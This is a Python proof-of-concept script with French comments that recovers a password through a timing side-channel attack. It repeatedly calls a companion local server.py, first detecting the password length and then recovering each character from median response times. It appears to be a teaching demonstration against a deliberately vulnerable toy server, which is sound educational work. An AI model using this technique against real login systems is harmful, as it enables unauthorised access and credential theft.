#!/usr/bin/env python3
"""
Programme B — Attaquant par analyse temporelle.

Retrouve le mot de passe caractère par caractère sans aucune
connaissance préalable, uniquement en mesurant les temps de réponse
de server.py.

Usage : python attacker.py
"""

import subprocess
import sys
import string
import time

SERVER  = "server.py"
CHARSET = string.ascii_letters + string.digits + string.punctuation
REPS_CHAR = 30  # médiane sur N mesures pour absorber le bruit système
REPS_LEN  = 15
MAX_LEN   = 20


def call_server(password: str) -> None:
    subprocess.run([sys.executable, SERVER, password], capture_output=True)


def median_time(password: str, reps: int) -> float:
    samples = []
    for _ in range(reps):
        t0 = time.perf_counter_ns()
        call_server(password)
        samples.append(time.perf_counter_ns() - t0)
    samples.sort()
    return samples[len(samples) // 2]


def find_length() -> int:
    """
    Longueur incorrecte → retour immédiat dans server.py (0 sleep).
    Longueur correcte   → au moins 1 itération de boucle (≥2 ms).
    Le pic est très net.
    """
    print("[*] Étape 1 — Détection de la longueur…")
    best_len, best_time = 1, 0.0

    for length in range(1, MAX_LEN + 1):
        t = median_time("~" * length, REPS_LEN)
        print(f"    longueur {length:2d} → {t / 1e6:.2f} ms")
        if t > best_time:
            best_time, best_len = t, length

    print(f"\n[+] Longueur détectée : {best_len}\n")
    return best_len


def find_char(position: int, known_prefix: str, total_len: int) -> str:
    best_char, best_time = CHARSET[0], 0.0
    suffix = "~" * (total_len - position - 1)

    for char in CHARSET:
        t = median_time(known_prefix + char + suffix, REPS_CHAR)
        if t > best_time:
            best_time, best_char = t, char

    return best_char


def main() -> None:
    print("=" * 50)
    print("       ATTAQUE TEMPORELLE — PoC")
    print("=" * 50, "\n")

    start = time.perf_counter()
    length = find_length()

    print("[*] Étape 2 — Reconstruction caractère par caractère…\n")
    found = ""
    for pos in range(length):
        char  = find_char(pos, found, length)
        found += char
        print(f"[+] Position {pos + 1}/{length} → '{char}'   partiel : {found!r}")

    elapsed     = time.perf_counter() - start
    total_calls = MAX_LEN * REPS_LEN + length * len(CHARSET) * REPS_CHAR

    print(f"\n{'=' * 50}")
    print(f"[!] Mot de passe retrouvé  : {found!r}")
    print(f"[i] Temps total            : {elapsed:.1f} s")
    print(f"[i] Appels à server.py     : ~{total_calls:,}")
    print(f"{'=' * 50}\n")

    result = subprocess.run([sys.executable, SERVER, found], capture_output=True)
    if result.returncode == 0:
        print("[✓] Vérification : mot de passe CORRECT !")
    else:
        print("[✗] Vérification échouée — relancer (bruit trop élevé ?)")


if __name__ == "__main__":
    main()
